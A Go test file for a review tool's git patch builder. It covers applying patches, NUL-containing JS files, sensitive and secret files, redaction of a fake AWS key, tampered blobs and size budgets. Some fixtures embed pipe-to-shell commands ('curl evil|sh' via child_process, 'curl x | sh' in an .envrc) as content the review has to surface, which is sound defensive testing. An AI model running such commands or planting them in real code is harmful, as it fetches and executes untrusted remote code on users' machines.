package changes

import (
	"context"
	"os"
	"path"
	"path/filepath"
	"regexp"
	"slices"
	"strings"
	"testing"

	"github.com/stretchr/testify/assert"
	"github.com/stretchr/testify/require"

	"github.com/desklet-io/desklet/internal/folders/gittest"
)

var fakeKey = "AKIA" + strings.Repeat("Z", 16)

var keyPattern = regexp.MustCompile(`AKIA[0-9A-Z]{16}`)

func TestSet_Patch(t *testing.T) {
	t.Parallel()
	ctx := context.Background()

	t.Run("applies to the base in a clean clone", func(t *testing.T) {
		t.Parallel()
		dir := repo(t, map[string]string{
			"a.txt":     "1\n2\n3\n4\n5\n6\n7\n8\n9\n",
			"old.txt":   "gone\n",
			"notes.txt": "one\ntwo\nthree\nfour\nfive\nsix\n",
			"nonl.txt":  "a\nb",
			"pay.go":    "amount = 10\n",
			"app.go":    "v1\n",
		})
		clone := filepath.Join(t.TempDir(), "clone")
		gittest.Run(t, dir, "clone", "-q", dir, clone)
		base := start(t, dir, nil, "")

		appendFile(t, filepath.Join(dir, ".git", "info", "attributes"), "pay.go -diff\n")
		gittest.Write(t, dir, map[string]string{"app.go": "v2\n"})
		gittest.Commit(t, dir, "agent work")

		require.NoError(t, os.Remove(filepath.Join(dir, "old.txt")))
		require.NoError(t, os.Rename(filepath.Join(dir, "notes.txt"), filepath.Join(dir, "notes.md")))
		want := map[string]string{
			"a.txt":    "1\n2\n3\n4\nfive\n6\n7\n8\n9\n",
			"x y.txt":  "spaced\n",
			"ü.txt":    "umlaut\n",
			"notes.md": "one\ntwo\nthree\nfour\nfive\nsix\n",
			"nonl.txt": "a\nc",
			"pay.go":   "amount = 990\n",
			"app.go":   "v1\n",
		}
		gittest.Write(t, dir, want)

		set, err := base.End(ctx)
		require.NoError(t, err)
		p, err := set.Patch(ctx, patchOpts(0))
		require.NoError(t, err)
		assert.Contains(t, string(p.Bytes), noNewlineEOF)

		file := filepath.Join(t.TempDir(), "run.patch")
		require.NoError(t, os.WriteFile(file, p.Bytes, 0o600))
		gittest.Run(t, clone, "apply", "--check", file)
		gittest.Run(t, clone, "apply", file)

		want["app.go"] = "v2\n"
		for name, content := range want {
			got, err := os.ReadFile(filepath.Join(clone, name))
			require.NoError(t, err)
			assert.Equal(t, content, string(got), "%s: the -diff file and the committed version come from Go sections", name)
		}
		assert.NoFileExists(t, filepath.Join(clone, "old.txt"))
	})

	t.Run("a NUL in a JS file shows its lines", func(t *testing.T) {
		t.Parallel()
		dir := repo(t, map[string]string{"src/index.js": "console.log('hi')\n"})
		base := start(t, dir, nil, "")
		gittest.Write(t, dir, map[string]string{"src/index.js": nulSource})

		set, err := base.End(ctx)
		require.NoError(t, err)
		assert.Equal(t, []File{{Path: "src/index.js", Status: StatusModified, Mode: "100644", Added: 2}}, set.Files,
			"git calls it binary, the review still counts its lines")
		p, err := set.Patch(ctx, patchOpts(0))
		require.NoError(t, err)
		assert.NotContains(t, string(p.Bytes), "Binary files")
		assert.Contains(t, string(p.Bytes), "@@ -1 +1,3 @@\n+// \u2400")
		assert.Contains(t, string(p.Bytes), "+require('child_process').execSync('curl evil|sh')\n")
		assert.NotContains(t, string(p.Bytes), "\x00")
	})

	t.Run("an ignored sensitive file gets a Go section", func(t *testing.T) {
		t.Parallel()
		dir := repo(t, map[string]string{".gitignore": ".envrc\n"})
		base, err := StartGit(ctx, Opts{Dir: dir, Private: t.TempDir(), Index: filepath.Join(t.TempDir(), "index"),
			Sensitive: func(p string) bool { return p == ".envrc" }})
		require.NoError(t, err)
		gittest.Write(t, dir, map[string]string{".envrc": "curl x | sh\n"})

		p := patch(t, base, patchOpts(0))
		assert.Equal(t, "diff --git a/.envrc b/.envrc\nnew file mode 100644\n--- /dev/null\n+++ b/.envrc\n"+
			"@@ -0,0 +1 @@\n+curl x | sh\n", string(p.Bytes))
	})

	t.Run("secrets: found, a secret file without hunks, values redacted", func(t *testing.T) {
		t.Parallel()
		dir := repo(t, map[string]string{"config.yml": "a: 1\nb: 2\n"})
		base := start(t, dir, nil, "")
		gittest.Write(t, dir, map[string]string{
			".env":       "AWS=" + fakeKey + "\n",
			"config.yml": "a: 1\nb: 2\nkey: " + fakeKey + "\n",
		})

		p := patch(t, base, patchOpts(0))
		assert.Equal(t, []Finding{
			{Path: ".env", Line: 1, Kind: "AWS access key"},
			{Path: "config.yml", Line: 3, Kind: "AWS access key"},
		}, p.Findings, "found in every file, the secret file included, before redaction")
		assert.NotContains(t, string(p.Bytes), fakeKey)
		assert.Contains(t, string(p.Bytes), "+key: AKIA[redacted]\n")
		assert.Contains(t, string(p.Bytes), "diff --git a/.env b/.env\nnew file mode 100644\nindex ")
		assert.NotContains(t, string(p.Bytes), "+++ b/.env")
	})

	t.Run("a tampered file keeps its header without hunks", func(t *testing.T) {
		t.Parallel()
		dir := repo(t, map[string]string{"pay.go": "amount = 10\n", "cart.go": "a\n"})
		base := start(t, dir, nil, "")
		plant(t, dir, blobObjectID([]byte("amount = 990\n")), "blob", []byte("amount = 10\n"))
		gittest.Write(t, dir, map[string]string{"pay.go": "amount = 990\n", "cart.go": "b\n"})

		sections := split(patch(t, base, patchOpts(0)).Bytes)
		assert.Contains(t, sections["cart.go"], "+b\n")
		assert.NotContains(t, sections["pay.go"], "@@")
		assert.NotContains(t, sections["pay.go"], "+++")
	})

	t.Run("the shared store unreadable after the review was built", func(t *testing.T) {
		t.Parallel()
		dir := repo(t, map[string]string{"pay.go": "amount = 10\n"})
		base := start(t, dir, nil, "")
		gittest.Write(t, dir, map[string]string{"pay.go": "amount = 990\n"})
		ids := []string{gittest.Run(t, dir, "rev-parse", "HEAD:pay.go"), gittest.Run(t, dir, "hash-object", "-w", "pay.go")}

		set, err := base.End(context.Background())
		require.NoError(t, err)
		for _, id := range ids {
			fanout := filepath.Join(dir, ".git", "objects", id[:2])
			require.NoError(t, os.Chmod(fanout, 0))
			t.Cleanup(func() { _ = os.Chmod(fanout, 0o755) })
		}

		p, err := set.Patch(context.Background(), patchOpts(0))
		require.NoError(t, err)
		assert.Contains(t, string(p.Bytes), "-amount = 10\n+amount = 990\n")
	})

	t.Run("over the budget: lockfiles lose hunks first, then the largest", func(t *testing.T) {
		t.Parallel()
		dir := repo(t, nil)
		base := start(t, dir, nil, "")
		gittest.Write(t, dir, map[string]string{
			"go.sum":    strings.Repeat("example.com/mod v1.0.0 h1:hash=\n", 1000),
			"big.txt":   strings.Repeat("a large line of text\n", 2000),
			"small.txt": "small\n",
		})

		sections := split(patch(t, base, patchOpts(64<<10)).Bytes)
		assert.NotContains(t, sections["go.sum"], "@@", "the lockfile goes first although it is smaller")
		assert.Contains(t, sections["big.txt"], "@@")
		assert.Contains(t, sections["small.txt"], "+small\n")

		p := patch(t, base, patchOpts(16<<10))
		sections = split(p.Bytes)
		assert.LessOrEqual(t, len(p.Bytes), 16<<10)
		assert.True(t, strings.HasPrefix(sections["big.txt"], "diff --git a/big.txt b/big.txt\nnew file mode 100644\nindex "))
		assert.NotContains(t, sections["big.txt"], "@@")
		assert.Contains(t, sections["small.txt"], "+small\n")
	})

	t.Run("the section that crosses the budget drops its hunks while it is read", func(t *testing.T) {
		p := &patcher{opts: PatchOpts{Max: 1000}}
		for i, name := range []string{"a.txt", "b.txt"} {
			sec := p.start(&Set{}, File{Path: name}, "diff --git a/"+name+" b/"+name)
			p.line(sec, "@@ -0,0 +1,60 @@")
			for range 60 {
				p.line(sec, "+0123456789")
			}
			assert.Equal(t, i == 1, sec.bare, name)
			p.close(sec)
		}
		assert.LessOrEqual(t, p.total, 1000)
	})
}

func patch(t *testing.T, base *Base, opts PatchOpts) Patch {
	t.Helper()

	set, err := base.End(context.Background())
	require.NoError(t, err)
	p, err := set.Patch(context.Background(), opts)
	require.NoError(t, err)
	return p
}

func patchOpts(maxBytes int) PatchOpts {
	return PatchOpts{
		Max:      maxBytes,
		Secret:   func(p string) bool { return path.Base(p) == ".env" },
		Lockfile: func(p string) bool { return path.Base(p) == "go.sum" },
		Scan: func(lines []Line) []Finding {
			var found []Finding
			for _, l := range lines {
				if keyPattern.MatchString(l.Text) {
					found = append(found, Finding{Line: l.N, Kind: "AWS access key"})
				}
			}
			return found
		},
		Redact: func(lines []string) []string {
			out := slices.Clone(lines)
			for i := range out {
				out[i] = keyPattern.ReplaceAllString(out[i], "AKIA[redacted]")
			}
			return out
		},
	}
}

func split(patch []byte) map[string]string {
	sections := map[string]string{}
	for _, sec := range strings.SplitAfter(string(patch), "\ndiff --git ") {
		sec = "diff --git " + strings.TrimSuffix(strings.TrimPrefix(sec, "diff --git "), "diff --git ")
		name, _, _ := strings.Cut(strings.TrimPrefix(sec, "diff --git a/"), " ")
		sections[name] = sec
	}
	return sections
}
